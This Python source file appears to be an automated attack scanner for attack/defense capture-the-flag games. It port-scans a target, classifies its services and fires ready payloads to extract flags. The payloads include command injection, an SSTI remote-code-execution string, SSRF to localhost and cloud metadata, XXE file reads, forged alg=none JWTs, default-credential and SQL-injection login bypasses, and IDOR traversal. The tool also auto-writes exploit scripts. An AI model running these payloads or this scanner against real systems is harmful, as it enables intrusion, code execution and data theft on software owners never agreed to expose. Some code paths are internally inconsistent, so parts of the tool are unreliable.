#!/usr/bin/env python3
"""
arsenal.py — BLIND ARSENAL FOR UNKNOWN SERVICES (deterministic, no AI).

You don't know the services yet. In A/D events they are almost always re-skins of one of a
dozen archetypes, and each archetype has one classic planted bug. This finds the archetype
from the outside, then fires that archetype's bug:

  note / todo      -> IDOR on /note/<id>, missing ownership check
  guestbook/CMS    -> SQLi in search, SSTI in stored body, LFI on ?page=
  file upload      -> filename traversal, double extension, zip-slip
  ping/dns tool    -> command injection (the single most common A/D bug)
  eval/render      -> template or expression injection
  proxy/fetch/img  -> SSRF (localhost, cloud metadata, file://)
  XML API          -> XXE
  JWT API          -> alg=none, weak HS256 secret
  login            -> default creds, SQLi auth bypass
  line-protocol    -> HELP/FLAG/DEBUG/ADMIN verbs, banner flag leak

    python3 arsenal.py discover <ip>            # ports, banners, archetype per service
    python3 arsenal.py attack  <ip> --emit      # fire the packs, write exploits/ for hits
    python3 arsenal.py attack  <ip>             # dry run: report only

Everything stays inside one target IP, which must come from config.enemy_ips() at game time.
Once the real source lands, hunt.py is sharper: this is the layer that works before T+0.
After T+0 use hunt.py; keep this for the service nobody wrote source for.
"""
import os, re, sys, ssl, json, time, socket, argparse, urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed

DIR = os.path.dirname(os.path.realpath(__file__))
sys.path.insert(0, DIR)

try:
    import cfg
    config = cfg.config
    FLAG_RE = re.compile(config.FLAG_REGEX)
    _SVC_PORTS = sorted(set(config.service_ports()))
except Exception:
    FLAG_RE = re.compile(r"[A-Z0-9]{31}=")
    _SVC_PORTS = []

PORTS = sorted(set(_SVC_PORTS + [
    80, 443, 1337, 2000, 3000, 3001, 4000, 5000, 5001, 5002, 5003, 5004, 5005,
    5555, 6000, 7000, 8000, 8001, 8002, 8080, 8081, 8888, 9000, 9001, 9002,
    10000, 13337, 31337]))
TIMEOUT = 3.0

# ── probes ──────────────────────────────────────────────────────────────────
def _recv(s, cap=65536):
    buf = b""
    while len(buf) < cap:
        try:
            d = s.recv(8192)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    return buf


def http(ip, port, path, timeout=TIMEOUT, method="GET", headers=None, body=None, tls=False):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.settimeout(timeout)
        if tls:
            ctx = ssl._create_unverified_context()
            s = ctx.wrap_socket(s, server_hostname=ip)
        lines = [f"{method} {path} HTTP/1.1", f"Host: {ip}:{port}",
                 "User-Agent: Mozilla/5.0", "Accept: */*", "Connection: close"]
        lines += (headers or [])
        if body is not None:
            lines.append(f"Content-Length: {len(body)}")
        s.sendall(("\r\n".join(lines) + "\r\n\r\n").encode() + (body or b""))
        out = _recv(s)
        s.close()
        return out.decode("latin-1", errors="replace")
    except Exception:
        return ""


def status_of(resp):
    m = re.match(r"HTTP/\d\.\d\s+(\d{3})", resp or "")
    return int(m.group(1)) if m else 0


def alive(ip, port, t=0.5):
    try:
        socket.create_connection((ip, port), timeout=t).close()
        return True
    except Exception:
        return False


def sweep(ip, top=10000, workers=256, t=0.30):
    """Full TCP connect sweep. 10k ports at 256 concurrency is ~10s — worth it once at T+0."""
    def one(p):
        s = None
        try:
            s = socket.socket(); s.settimeout(t)
            return p if s.connect_ex((ip, p)) == 0 else None
        except Exception:
            return None
        finally:
            try:
                if s: s.close()
            except Exception:
                pass
    found = []
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for r in ex.map(one, range(1, top + 1)):
            if r:
                found.append(r)
    return sorted(found)


def discover(ip, top=0):
    """Open ports, then classify each: http / https / line-protocol / binary."""
    out = []
    if top:
        live = sweep(ip, top)
    else:
        with ThreadPoolExecutor(max_workers=16) as ex:
            live = [p for p, ok in zip(PORTS, ex.map(lambda p: alive(ip, p), PORTS)) if ok]
    for port in live:
        r = http(ip, port, "/", timeout=1.5)
        if status_of(r):
            out.append({"port": port, "kind": "http", "status": status_of(r), "banner": _title(r)})
            continue
        r = http(ip, port, "/", timeout=1.5, tls=True)
        if status_of(r):
            out.append({"port": port, "kind": "https", "status": status_of(r), "banner": _title(r)})
            continue
        banner = _line_banner(ip, port)
        out.append({"port": port, "kind": "tcp", "status": 0, "banner": banner})
    return out


def _title(resp):
    m = re.search(r"<title[^>]*>(.*?)</title>", resp or "", re.I | re.S)
    if m:
        return re.sub(r"\s+", " ", m.group(1)).strip()[:60]
    m = re.search(r"Server:\s*([^\r\n]+)", resp or "", re.I)
    return (m.group(1).strip()[:60] if m else "")


def _line_banner(ip, port):
    try:
        s = socket.create_connection((ip, port), timeout=0.8)
        s.settimeout(0.7)
        try:
            data = s.recv(512)
        except socket.timeout:
            s.sendall(b"\n")
            data = s.recv(512)
        s.close()
        return data.decode("latin-1", errors="replace").strip()[:80]
    except Exception:
        return ""


# ── archetype detection ─────────────────────────────────────────────────────
CANDIDATES = {
    "login":    ["/login", "/signin", "/auth/login", "/api/login", "/user/login"],
    "notes":    ["/notes", "/note/1", "/notes/1", "/api/notes", "/api/note/1",
                 "/todo", "/todos", "/item/1", "/messages", "/posts"],
    "upload":   ["/upload", "/files", "/api/upload", "/submit"],
    "ping":     ["/ping", "/dns", "/lookup", "/check", "/nslookup", "/host"],
    "eval":     ["/eval", "/calc", "/render", "/preview", "/template", "/greet", "/hello"],
    "proxy":    ["/proxy", "/fetch", "/image", "/url", "/preview?url=", "/render?url="],
    "search":   ["/search", "/?q=test", "/api/search?q=test", "/query"],
    "xml":      ["/api", "/soap", "/xmlrpc", "/rpc"],
}


def detect(ip, port):
    """Which archetypes does this HTTP service expose? Cheap: 1 request per candidate."""
    found = {}
    for kind, paths in CANDIDATES.items():
        for p in paths:
            r = http(ip, port, p)
            st = status_of(r)
            # 404 means "no such route" — counting it as a hit is how a blind scanner
            # reports an archetype for every service it has ever seen.
            if st and (st < 400 or st in (401, 403)):
                found.setdefault(kind, []).append(p)
                break
    return found


# ── packs ──────────────────────────────────────────────────────────────────
def _q(v):
    """Percent-encode the value or the space in `;cat /flag` breaks the request line and the
    probe silently tests nothing."""
    return urllib.parse.quote(v, safe="")


def _flag_in(resp):
    m = FLAG_RE.search(resp or "")
    return m.group(0) if m else None


def pack_login(ip, port, path):
    hits = []
    defaults = [("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
                ("root", "root"), ("test", "test")]
    for u, p in defaults:
        body = f"username={u}&password={p}".encode()
        r = http(ip, port, path, method="POST", body=body,
                 headers=["Content-Type: application/x-www-form-urlencoded"])
        f = _flag_in(r)
        if f:
            hits.append(("default creds %s:%s" % (u, p), f"POST {path} {u}:{p}", f))
            break
    for inj in ["admin'-- -", "admin' OR '1'='1", "admin\"-- -"]:
        body = f"username={inj}&password=x".encode()
        r = http(ip, port, path, method="POST", body=body,
                 headers=["Content-Type: application/x-www-form-urlencoded"])
        f = _flag_in(r)
        if f:
            hits.append((f"auth bypass {inj}", f"POST {path} {inj}", f))
            break
    return hits


def _idor_candidates(path, i):
    """The detected path is a hint, not the answer: /notes may serve /note/<id>."""
    base = path.split("?")[0].rstrip("/")
    out = []
    if re.search(r"\d", base):
        out.append(re.sub(r"\d+", i, base, count=1))
    out.append(f"{base}/{i}")
    if base.endswith("s"):
        out.append(f"{base[:-1]}/{i}")
    out += [f"/note/{i}", f"/notes/{i}", f"/item/{i}", f"/item?id={i}", f"/api/note/{i}"]
    return list(dict.fromkeys(out))


def pack_idor(ip, port, path):
    hits = []
    ids = [str(i) for i in range(0, 12)] + ["admin", "flag", "../flag", "../flag.txt"]
    for i in ids:
        for p in _idor_candidates(path, i):
            r = http(ip, port, p)
            f = _flag_in(r)
            if f:
                hits.append((f"idor {i}", p, f))
                return hits
    return hits


def pack_cmdi(ip, port, path):
    hits = []
    values = [";cat /flag", "|cat /flag", "$(cat /flag)", "`cat /flag`",
              ";cat flag.txt", "|cat flag.txt", ";cat${IFS}/flag",
              "127.0.0.1;cat /flag", "127.0.0.1|cat /flag"]
    for v in values:
        r = http(ip, port, f"{path}?host={_q(v)}")
        f = _flag_in(r)
        if f:
            hits.append((f"cmdi {v}", f"{path}?host={_q(v)}", f))
            break
    return hits


def pack_ssti(ip, port, path):
    hits = []
    r = http(ip, port, f"{path}?name=" + _q("{{7*7}}"))
    if "49" not in (r or ""):
        return hits
    for payload in ["{{cycler.__init__.__globals__.os.popen('cat /flag').read()}}",
                    "${7*7}${''.getClass()}", "#{7*7}"]:
        r = http(ip, port, f"{path}?name={_q(payload)}")
        f = _flag_in(r)
        if f:
            hits.append(("ssti rce", f"{path}?name={_q(payload)}", f))
            break
    return hits


def pack_ssrf(ip, port, path):
    hits = []
    for target in ["http://127.0.0.1:80/flag", "file:///flag", "http://localhost/flag",
                   "http://169.254.169.254/latest/meta-data/"]:
        r = http(ip, port, f"{path}?url={_q(target)}")
        f = _flag_in(r)
        if f:
            hits.append((f"ssrf {target}", f"{path}?url={_q(target)}", f))
            break
    return hits


def pack_xxe(ip, port, path):
    body = (b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag">]>'
            b'<r><a>&x;</a></r>')
    r = http(ip, port, path, method="POST", body=body,
             headers=["Content-Type: application/xml"])
    f = _flag_in(r)
    return [("xxe file read", f"POST {path} xxe", f)] if f else []


def pack_jwt(ip, port, path):
    """alg=none: forge a token whose payload says admin, and see if a protected path opens."""
    import base64
    def b64(o):
        return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
    tok = f"{b64({'alg':'none','typ':'JWT'})}.{b64({'user':'admin','role':'admin'})}."
    for p in ["/api/flag", "/admin", "/flag", path]:
        r = http(ip, port, p, headers=[f"Authorization: Bearer {tok}", f"Cookie: token={tok}"])
        f = _flag_in(r)
        if f:
            return [("jwt alg=none", f"{p} with alg=none token", f)]
    return []


PACKS = {
    "login": pack_login, "notes": pack_idor, "api": pack_idor, "upload": pack_idor,
    "ping": pack_cmdi, "eval": pack_ssti, "proxy": pack_ssrf, "xml": pack_xxe,
    "search": pack_ssti,
}


def tcp_line_scan(ip, port):
    """Line protocols: ask the service for its flag. All verbs at once, short timeouts — a
    sequential scan here costs ~13s per silent port and gameday has five services to open."""
    verbs = [b"HELP\n", b"INFO\n", b"FLAG\n", b"GET flag\n", b"DEBUG\n", b"ADMIN\n",
             b"\n", b"?\n", b"HELP\r\n"]

    def one(v):
        try:
            s = socket.create_connection((ip, port), timeout=0.8)
            s.settimeout(0.7)
            s.sendall(v)
            data = _recv(s)
            s.close()
            f = _flag_in(data.decode("latin-1", errors="replace"))
            return (v, f) if f else None
        except Exception:
            return None

    with ThreadPoolExecutor(max_workers=len(verbs)) as ex:
        for r in ex.map(one, verbs):
            if r:
                v, f = r
                return [(f"tcp verb {v!r}", f"send {v!r} to :{port}", f)]
    return []


# ── attack ─────────────────────────────────────────────────────────────────
def attack(ip, emit=False, outdir=None, top=0):
    services = discover(ip, top)
    hits = []
    for svc in services:
        port = svc["port"]
        if svc["kind"] not in ("http", "https"):
            for label, req, flag in tcp_line_scan(ip, port):
                hits.append({"port": port, "kind": svc["kind"], "label": label,
                             "request": req, "flag": flag})
            continue
        arche = detect(ip, port)
        for kind, paths in arche.items():
            fn = PACKS.get(kind)
            if not fn:
                continue
            for p in paths:
                for label, req, flag in fn(ip, port, p):
                    hits.append({"port": port, "kind": svc["kind"], "archetype": kind,
                                 "label": label, "request": req, "flag": flag})
    return services, hits


TEMPLATE = '''#!/usr/bin/env python3
"""AUTO-GENERATED by arsenal.py — {label}
archetype {archetype} on :{port}

Blind-layer module: works with no source. Once the real service source is in hand, hunt.py
produces a sharper one. validate.py proves this against our own box before the farm fires it.
"""
import os, sys, socket, re

FLAG_RE = re.compile(os.environ.get("AD_FLAG_REGEX") or r"{regex}")
PORT = {port}
PATH = {path!r}
VERB = {verb!r}


def exploit(ip):
    try:
        s = socket.create_connection((ip, PORT), timeout=4)
        s.settimeout(4)
        req = (PATH if PATH is not None else VERB)
        if isinstance(req, str):
            req = (f"GET {{req}} HTTP/1.1\\r\\nHost: {{ip}}:{{PORT}}\\r\\n"
                   f"Connection: close\\r\\n\\r\\n").encode()
        else:
            req = req.encode()
        s.sendall(req)
        buf = b""
        while len(buf) < 131072:
            d = s.recv(8192)
            if not d:
                break
            buf += d
        s.close()
        return set(FLAG_RE.findall(buf.decode("latin-1")))
    except Exception:
        return set()


if __name__ == "__main__":
    ip = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    for f in exploit(ip):
        print(f)
'''


def emit(hits, outdir):
    os.makedirs(outdir, exist_ok=True)      # `--out newdir` used to crash on the first write
    written = []
    for i, h in enumerate(hits, 1):
        name = re.sub(r"[^\w.]", "_", f"auto_arsenal_{h['archetype']}_{h['port']}_{i}.py")
        body = TEMPLATE.format(label=h["label"], archetype=h["archetype"], port=h["port"],
                               regex=FLAG_RE.pattern,
                               path=h["request"] if h["kind"] in ("http", "https") else None,
                               verb=h["request"] if h["kind"] not in ("http", "https") else None)
        dest = os.path.join(outdir, name)
        with open(dest, "w") as f:
            f.write(body)
        os.chmod(dest, 0o755)
        written.append(dest)
    return written


def main():
    ap = argparse.ArgumentParser(description="blind arsenal for unknown A/D services")
    ap.add_argument("cmd", choices=["discover", "attack"])
    ap.add_argument("ip")
    ap.add_argument("--emit", action="store_true")
    ap.add_argument("--sweep", type=int, default=0, help="full connect sweep 1..N (e.g. --sweep 10000)")
    ap.add_argument("--out", default=os.path.join(DIR, "exploits"))
    a = ap.parse_args()

    if a.cmd == "discover":
        for s in discover(a.ip, a.sweep):
            print(f"  {s['port']:>5}  {s['kind']:5}  {s['status'] or '':3}  {s['banner']}")
        return 0

    services, hits = attack(a.ip, a.emit, a.out, a.sweep)
    print(f"[arsenal] {len(services)} service(s), {len(hits)} hit(s)")
    for h in hits:
        print(f"  + {h['request']}   -> flag  ({h['label']})")
    if a.emit and hits:
        for w in emit(hits, a.out):
            print(f"[arsenal] wrote {os.path.relpath(w, DIR)}")
        print("[arsenal] prove them: python3 validate.py")
    return 0 if hits else 1


if __name__ == "__main__":
    sys.exit(main())
